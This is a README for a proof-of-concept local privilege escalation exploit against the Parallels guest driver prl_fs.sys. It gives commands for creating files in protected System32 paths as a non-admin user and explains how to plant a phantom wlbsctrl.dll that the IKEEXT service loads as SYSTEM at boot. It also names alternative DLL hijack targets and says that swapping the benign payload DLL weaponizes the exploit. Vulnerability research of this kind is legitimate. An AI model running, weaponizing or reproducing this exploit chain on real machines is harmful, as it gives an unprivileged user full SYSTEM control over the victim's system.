# PoC — prl_fs.sys (PrlMiniRdr) LPE

Prebuilt ARM64 binaries are in `bin/`. Rebuild with `build.cmd` from a VS 2022 (ARM64) toolchain.

## Files
- `prlfs_lpe.c` / `bin/prlfs_lpe.exe` — the exploit. Run as a **standard (non-admin) user** in the Parallels guest.
- `payload.c` / `bin/payload.dll` — benign proof DLL; its `DllMain` records the loading token's SID to
  `C:\pesc_lab\SYSTEM_PROOF.txt` and runs `whoami /all` → `C:\pesc_lab\system_whoami.txt`. Replace with your own
  payload DLL to weaponize.

## Usage

```
:: 1) Prove protected-path file CREATE (benign; creates an empty file in System32).
::    The target must not already exist and its parent directory must:
prlfs_lpe.exe --touch "C:\Windows\System32\poc_marker.txt"

:: 2) Create a NEW file with chosen content in a protected directory (copy a source file to an absent destination):
prlfs_lpe.exe "C:\Windows\System32\anything.dat" "C:\path\to\source.bin"

:: 3) Full LPE (default): plant payload.dll as the IKEEXT phantom wlbsctrl.dll
prlfs_lpe.exe
::   -> payload runs as SYSTEM when IKEEXT starts (next boot; IKEEXT is Auto-start)
```

This is a create primitive, not an overwrite: the driver uses `FILE_OPEN_IF`, so a destination that already exists is
only opened, keeps its owner and DACL, and the PoC's write to it fails. `--touch` reports `ok=1` in that case too, so
an `ok=1` proves a create only when the target was absent beforehand.

The default run requires `payload.dll` in the current directory. The payload writes its proof to `C:\pesc_lab\`
(create that dir or edit `PROOF_DIR`/`PROOF_FILE` in `payload.c`).

## Trigger notes
- `wlbsctrl.dll` is loaded by **IKEEXT** at service start — guaranteed on the next **reboot** (IKEEXT is Auto).
- Alternatives the same primitive can plant: `WptsExtensions.dll` (Task Scheduler), `TSMSISrv.dll` (SessionEnv).
- No service-restart privilege is needed by the attacker; SYSTEM loads the planted DLL on its own at boot.

## Cleanup
The PoC does not clean up after itself. The default run leaves `C:\Windows\System32\wlbsctrl.dll`, which IKEEXT loads
as SYSTEM at every start until it is deleted, plus the proof files in `C:\pesc_lab\`. Before the DLL has been loaded,
the user who planted it owns it and can delete it. Once IKEEXT has loaded it, the service has to be stopped first,
which needs an administrator:
```
sc stop IKEEXT
del C:\Windows\System32\wlbsctrl.dll
del C:\pesc_lab\SYSTEM_PROOF.txt C:\pesc_lab\system_whoami.txt
sc start IKEEXT
```
Also delete any `--touch` marker files. In the recorded lab test the DLL removal and IKEEXT restart were done by hand
as an administrator.

> Lab/authorized use only.
